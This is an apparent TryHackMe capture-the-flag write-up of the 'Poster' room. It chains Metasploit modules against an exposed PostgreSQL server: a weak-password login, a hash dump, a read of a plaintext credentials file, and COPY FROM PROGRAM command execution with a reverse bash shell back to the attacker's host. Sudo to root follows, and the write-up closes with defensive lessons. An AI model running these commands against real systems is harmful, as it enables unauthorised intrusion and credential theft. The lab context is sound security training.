Poster - TryHackMe | PostgreSQL Misconfiguration to Root
Overview
Room: Poster
Difficulty: Medium
Focus: PostgreSQL Misconfiguration, Credential Exposure, RCE, Linux Privilege Escalation

The main idea of this room: a database service exposed to the internet, excessive privileges, and sensitive data stored in plaintext files.

Enumeration
nmap -sV -sS -Pn -n <TARGET_IP>
Results:

22/tcp - OpenSSH 7.2p2 Ubuntu
80/tcp - Apache httpd 2.4.18
5432/tcp - PostgreSQL DB 9.5.8 - 9.5.10
Key observation: PostgreSQL was exposed on port 5432, which alone is a major risk.

The website on port 80 was a static page with no login and no clear attack surface. So the focus moved entirely to PostgreSQL.

PostgreSQL - Credential Login
msfconsole
use auxiliary/scanner/postgres/postgres_login
set RHOSTS <TARGET_IP>
run
I got access to the postgres account with a weak password.

PostgreSQL - Hashdump
use auxiliary/scanner/postgres/postgres_hashdump
set RHOSTS <TARGET_IP>
set USERNAME postgres
set PASSWORD [REDACTED]
run
Result: Password hashes were dumped for several users:
darkstart, poster, postgres, sistemas, ti, tryhackme

Important note: PostgreSQL stores passwords in the format md5(password + username).

PostgreSQL - File Read / Credential Exposure
Using postgres_readfile, I was able to read files from the system:

use auxiliary/admin/postgres/postgres_readfile
set RHOSTS <TARGET_IP>
set USERNAME postgres
set PASSWORD [REDACTED]
set RFILE /home/dark/credentials.txt
run
The file contained credentials for user dark:

User: dark
Password: [REDACTED]
This was the first real foothold.

PostgreSQL - RCE via COPY FROM PROGRAM
PostgreSQL 9.5 supports COPY FROM PROGRAM, which allows a superuser to execute OS commands.

use exploit/multi/postgres/postgres_copy_from_program_cmd_exec
set RHOSTS <TARGET_IP>
set USERNAME postgres
set PASSWORD [REDACTED]
set LHOST <YOUR_IP>
set LPORT 7777
set payload cmd/unix/reverse_bash
run
Result: Got a shell as postgres.

Lateral Movement to alison
After enumeration, I reached user alison, who had:

sudo -l
User alison may run the following commands on ubuntu:
    (ALL : ALL) ALL
Then I got the user flag:

cat ~/user.txt
# THM{[REDACTED]}
Privilege Escalation to Root
During enumeration, I found an interesting cron job:

cat /etc/crontab
It contained:

* * * * * root cd /opt/ufw && bash ufw.sh
I also checked capabilities:

getcap -r / 2>/dev/null
But the clearest and simplest path was alison's sudo privileges:

sudo -l
sudo su
whoami
# root
Then:

cat /root/root.txt
# THM{[REDACTED]}
Attack Chain
Nmap -> Discovered PostgreSQL on 5432
Postgres Login -> Weak password for postgres
Hashdump -> Dumped user hashes
Readfile -> Read /home/dark/credentials.txt
RCE -> COPY FROM PROGRAM -> Shell as postgres
Lateral Movement -> alison
User Flag
Privilege Escalation -> sudo su from alison
Root Flag
Lessons Learned
Do not expose a database to the internet.
A weak password breaks any other hardening.
Do not store credentials in plaintext files.
sudo (ALL : ALL) ALL practically means root.
Cron jobs running as root must be reviewed carefully.
Tools Used
Nmap, Metasploit, PostgreSQL, Linux Enumeration

LinkedIn Post - Copy From Here
Solved the Poster room on TryHackMe ✅

A Medium room, but the lesson in it is heavy.

It started with PostgreSQL exposed on port 5432.
A weak password for the postgres account opened everything:

Hashdump for users
File Read and got dark's credentials from /home/dark/credentials.txt
RCE via COPY FROM PROGRAM and got a shell as postgres
Lateral movement to alison
User Flag
Then sudo su -> root
Root Flag
Top 3 lessons from this room:
1- A database should never be exposed to the internet.
2- Credentials in plaintext files are a disaster.
3- sudo (ALL : ALL) ALL means this user is practically root.

This room confirmed for me that correct enumeration wins, not having many tools.



